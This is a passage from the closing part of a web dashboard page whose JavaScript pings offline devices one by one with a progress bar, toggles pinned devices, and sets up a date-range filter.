                        // Step 1: Get device list
                        fetch("include/ping_offline.php", { method: "POST" })
                            .then(r => r.json())
                            .then(data => {
                                if (data.status !== "ready" || !data.devices.length) {
                                    statusBox.innerHTML = "<b>No offline devices found</b>";
                                    Swal.update({ showConfirmButton: true });
                                    return;
                                }

                                const devices = data.devices;
                                let i = 0;

                                function processNext() {
                                    if (i >= devices.length) {
                                        statusBox.innerHTML = "<b>✅ Done! All devices processed.</b>";
                                        Swal.update({ showConfirmButton: true });
                                        return;
                                    }

                                    const dev = devices[i];
                                    fetch("include/ping_offline.php", {
                                        method: "POST",
                                        headers: { "Content-Type": "application/x-www-form-urlencoded" },
                                        body: "step=1&device_id=" + encodeURIComponent(dev)
                                    })
                                        .then(r => r.json())
                                        .then(res => {
                                            // Update progress bar
                                            i++;
                                            const percent = Math.round((i / devices.length) * 100);
                                            progressBar.style.width = percent + "%";
                                            progressBar.innerText = percent + "%";

                                            // Status message
                                            if (res.status === "success") {
                                                statusBox.innerHTML = ``;
                                            } else if (res.status === "archived") {
                                                statusBox.innerHTML = ``;
                                            } else {
                                                statusBox.innerHTML = ``;
                                            }

                                            setTimeout(processNext, 300);
                                        })
                                        .catch(() => {
                                            i++;
                                            const percent = Math.round((i / devices.length) * 100);
                                            progressBar.style.width = percent + "%";
                                            progressBar.innerText = percent + "%";

                                            statusBox.innerHTML = `❌ ${dev} → Request failed`;
                                            processNext();
                                        });
                                }

                                processNext();
                            });
                    }
                });
            });
            document.querySelectorAll('.toggle-pin').forEach(star => {
                star.addEventListener('click', function () {
                    const deviceId = this.dataset.id;
                    fetch('include/toggle_pin.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: 'device_id=' + encodeURIComponent(deviceId)
                    })
                        .then(r => r.json())
                        .then(data => {
                            if (data.success) {
                                if (data.pinned == 1) {
                                    this.classList.remove('ti-star-off', 'text-muted');
                                    this.classList.add('ti-star', 'text-warning');
                                } else {
                                    this.classList.remove('ti-star', 'text-warning');
                                    this.classList.add('ti-star-off', 'text-muted');
                                }
                            } else {
                                alert(data.error || "Failed to update pin");
                            }
                        });
                });
            });

        </script>
        <script>
            flatpickr("#dateFilter", {
                mode: "range",
                dateFormat: "Y-m-d",
                rangeSeparator: " to ",   // 🔹 force same separator your PHP expects
                defaultDate: "<?php echo htmlspecialchars($_GET['date'] ?? '') ?>",
                onChange: function (selectedDates, dateStr) {
                    document.getElementById("filter-form").submit();
                }
            });

            document.getElementById("dateFilterBtn").addEventListener("click", () => {
                document.querySelector("#dateFilter")._flatpickr.open();
            });
        </script>


</body>

</html>